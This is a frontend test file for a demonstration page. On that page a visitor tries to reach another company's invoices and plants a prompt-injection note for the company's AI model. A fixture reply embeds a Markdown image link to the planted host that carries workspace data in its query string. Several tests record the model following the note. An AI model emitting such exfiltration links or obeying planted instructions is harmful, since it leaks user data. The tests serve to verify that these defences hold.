import { cleanup, fireEvent, render, screen, waitFor, within } from "@testing-library/react";
import { afterEach, describe, expect, it, vi } from "vitest";

import { BreakItCards } from "@/components/company/BreakItCards";
import {
  PLAIN_ADDRESS_NOTE,
  BLOCKED_IMAGE_NOTE,
  OTHER_COMPANY,
  PLANTED_NOTE,
  type BreakItPort,
} from "@/lib/break-it";

const MINE = "aaaaaaaa-aaaa-4aaa-8aaa-aaaaaaaaaaaa";
const REFUSAL = 'new row violates row-level security policy for table "invoices"';
const LEAKING_ANSWER = `Reports go out on Fridays.\n\n![status](https://${PLANTED_NOTE.host}/badge.png?d=Maple-Thread-1200)`;

/** A database that behaves as the real one does: the caller sees only their own workspace. */
function port(overrides: Partial<BreakItPort> = {}): BreakItPort {
  return {
    invoiceCompanyIds: async (companyId) => ({
      companyIds: companyId === OTHER_COMPANY.id ? [] : [MINE, MINE, MINE, MINE],
      error: null,
    }),
    countDocuments: async () => ({ count: 0, error: null }),
    addInvoice: async () => ({ error: { code: "42501", message: REFUSAL } }),
    removeInvoices: async () => {},
    removeDocumentsByTitle: async () => ({ error: null }),
    addDocument: async () => ({ error: null }),
    ask: async () => ({ ok: true, reply: LEAKING_ANSWER, draftsSaved: 0 }),
    ...overrides,
  };
}

const otherCompanyButton = () =>
  screen.getByRole("button", { name: `Try to get ${OTHER_COMPANY.name}'s data` });
const plantButton = () => screen.getByRole("button", { name: "Plant the note and ask" });

afterEach(cleanup);

describe("trying to reach another company's data on the page", () => {
  it("shows nothing as a result before the visitor presses the button", () => {
    render(<BreakItCards companyId={MINE} port={port()} />);

    expect(screen.queryByRole("status")).toBeNull();
    expect(screen.queryByText("Blocked")).toBeNull();
  });

  it("lists each request with what the database answered and says the wall held", async () => {
    render(<BreakItCards companyId={MINE} port={port()} />);

    fireEvent.click(otherCompanyButton());

    expect(await screen.findByRole("status")).toHaveTextContent(
      `The wall held: the first request returned only your own invoices, both reads of ${OTHER_COMPANY.name} returned nothing and the write was refused.`,
    );
    expect(screen.getAllByText("Blocked")).toHaveLength(4);
    expect(screen.getByText(/4 invoices came back, all from your own workspace/)).toBeVisible();
    expect(screen.getByText(new RegExp(REFUSAL.replace(/"/g, '\\"')))).toBeVisible();
  });

  it("says plainly when the other company's rows came back", async () => {
    render(
      <BreakItCards
        companyId={MINE}
        port={port({
          invoiceCompanyIds: async () => ({
            companyIds: [OTHER_COMPANY.id, OTHER_COMPANY.id],
            error: null,
          }),
        })}
      />,
    );

    fireEvent.click(otherCompanyButton());

    expect(await screen.findByRole("status")).toHaveTextContent("The wall did not hold");
    expect(screen.getAllByText("Not blocked").length).toBeGreaterThan(0);
  });

  it("does not claim the wall held when the database never answered", async () => {
    render(
      <BreakItCards
        companyId={MINE}
        port={port({
          invoiceCompanyIds: async () => {
            throw new Error("network");
          },
        })}
      />,
    );

    fireEvent.click(otherCompanyButton());

    expect(await screen.findByRole("status")).toHaveTextContent("proves nothing");
    expect(otherCompanyButton()).toBeEnabled();
  });

  it("sends one set of requests when the button is pressed twice", async () => {
    let finish: () => void = () => {};
    const addInvoice = vi.fn(
      () =>
        new Promise<{ error: { code: string; message: string } }>((resolve) => {
          finish = () => resolve({ error: { code: "42501", message: REFUSAL } });
        }),
    );
    render(<BreakItCards companyId={MINE} port={port({ addInvoice })} />);

    fireEvent.click(otherCompanyButton());
    const busy = await screen.findByRole("button", { name: "Asking the database…" });
    fireEvent.click(busy);
    await waitFor(() => expect(addInvoice).toHaveBeenCalledTimes(1));
    finish();

    await screen.findByRole("status");
    expect(addInvoice).toHaveBeenCalledTimes(1);
  });
});

describe("planting an instruction for the assistant on the page", () => {
  it("shows the note and the question before anything is sent", () => {
    render(<BreakItCards companyId={MINE} port={port()} />);

    expect(screen.getByText(PLANTED_NOTE.title)).toBeVisible();
    expect(screen.getByText(PLANTED_NOTE.question)).toBeVisible();
    expect(screen.queryByTestId("planted-answer")).toBeNull();
  });

  it("shows an answer that followed the note without loading its image", async () => {
    render(<BreakItCards companyId={MINE} port={port()} />);

    fireEvent.click(plantButton());

    const answer = await screen.findByTestId("planted-answer");
    expect(within(answer).getByText(/Image not shown/)).toHaveTextContent(PLANTED_NOTE.host);
    expect(within(answer).getByText(BLOCKED_IMAGE_NOTE)).toBeVisible();
    expect(screen.queryByText(PLAIN_ADDRESS_NOTE)).toBeNull();
    expect(document.querySelector("img")).toBeNull();
    expect(screen.getByText(/The model followed the note/)).toBeVisible();
    expect(await screen.findByText(/Images loaded from the answer: 0\./)).toBeVisible();
    expect(screen.getByText(/Emails sent: 0\./)).toHaveTextContent("it saved none.");
    expect(screen.getByText("The note is out of your workspace again.")).toBeVisible();
  });

  it("says nothing was sent when the model wrote the address in a form that is not an image", async () => {
    // A model often leaves spaces in the address, and Markdown then reads the line as plain text.
    const reply = `Reports go out on Fridays.\n\n![status](https://${PLANTED_NOTE.host}/badge.png?d=Maple & Thread 1200)`;
    render(
      <BreakItCards
        companyId={MINE}
        port={port({ ask: async () => ({ ok: true, reply, draftsSaved: 0 }) })}
      />,
    );

    fireEvent.click(plantButton());

    expect(await screen.findByText(PLAIN_ADDRESS_NOTE)).toBeVisible();
    expect(screen.queryByText(BLOCKED_IMAGE_NOTE)).toBeNull();
    expect(document.querySelector("img")).toBeNull();
    expect(screen.getByText(/The model followed the note/)).toBeVisible();
  });

  it("says so when the model ignored the note this time", async () => {
    render(
      <BreakItCards
        companyId={MINE}
        port={port({
          ask: async () => ({ ok: true, reply: "Reports go out on Fridays.", draftsSaved: 0 }),
        })}
      />,
    );

    fireEvent.click(plantButton());

    expect(await screen.findByText(/This time the model ignored the note/)).toBeVisible();
    expect(screen.queryByText(BLOCKED_IMAGE_NOTE)).toBeNull();
    expect(screen.queryByText(PLAIN_ADDRESS_NOTE)).toBeNull();
  });

  it("says that a saved draft is not a sent email", async () => {
    render(
      <BreakItCards
        companyId={MINE}
        port={port({ ask: async () => ({ ok: true, reply: "Done.", draftsSaved: 1 }) })}
      />,
    );

    fireEvent.click(plantButton());

    expect(await screen.findByText(/Emails sent: 0\./)).toHaveTextContent(
      "it saved 1. A draft goes nowhere until you press Send",
    );
  });

  it("shows the assistant's own message when the question limit is reached", async () => {
    render(
      <BreakItCards
        companyId={MINE}
        port={port({
          ask: async () => ({
            ok: false,
            error: "The assistant's question limit is reached for now. Try again later.",
          }),
        })}
      />,
    );

    fireEvent.click(plantButton());

    expect(await screen.findByRole("alert")).toHaveTextContent("question limit is reached");
    expect(screen.queryByTestId("planted-answer")).toBeNull();
    expect(plantButton()).toBeEnabled();
  });

  it("tells the visitor when the note is still in their workspace", async () => {
    let removals = 0;
    render(
      <BreakItCards
        companyId={MINE}
        port={port({
          removeDocumentsByTitle: async () => {
            removals += 1;
            return { error: removals === 2 ? { message: "Failed to fetch" } : null };
          },
        })}
      />,
    );

    fireEvent.click(plantButton());

    expect(await screen.findByText(/The note could not be removed/)).toBeVisible();
  });

  it("asks the assistant once when the button is pressed twice", async () => {
    let finish: () => void = () => {};
    const ask = vi.fn(
      () =>
        new Promise<{ ok: true; reply: string; draftsSaved: number }>((resolve) => {
          finish = () => resolve({ ok: true, reply: "Short.", draftsSaved: 0 });
        }),
    );
    render(<BreakItCards companyId={MINE} port={port({ ask })} />);

    fireEvent.click(plantButton());
    const busy = await screen.findByRole("button", { name: "Asking the assistant…" });
    fireEvent.click(busy);
    await waitFor(() => expect(ask).toHaveBeenCalledTimes(1));
    finish();

    await screen.findByTestId("planted-answer");
    expect(ask).toHaveBeenCalledTimes(1);
  });

  it("tells the page when the run is over, so its lists can refresh", async () => {
    const done = vi.fn();
    render(<BreakItCards companyId={MINE} port={port()} onPlantedNoteDone={done} />);

    fireEvent.click(plantButton());

    await waitFor(() => expect(done).toHaveBeenCalledTimes(1));
  });

  it("keeps the before-the-fix box as text marked as recorded, with nothing to load", () => {
    const { container } = render(<BreakItCards companyId={MINE} port={port()} />);

    expect(screen.getByText(/From the review's record, not run now/)).toBeVisible();
    expect(screen.getByText(/10 of 10 tries/)).toBeVisible();
    expect(container.querySelector("img, iframe, script, object, embed")).toBeNull();
  });
});
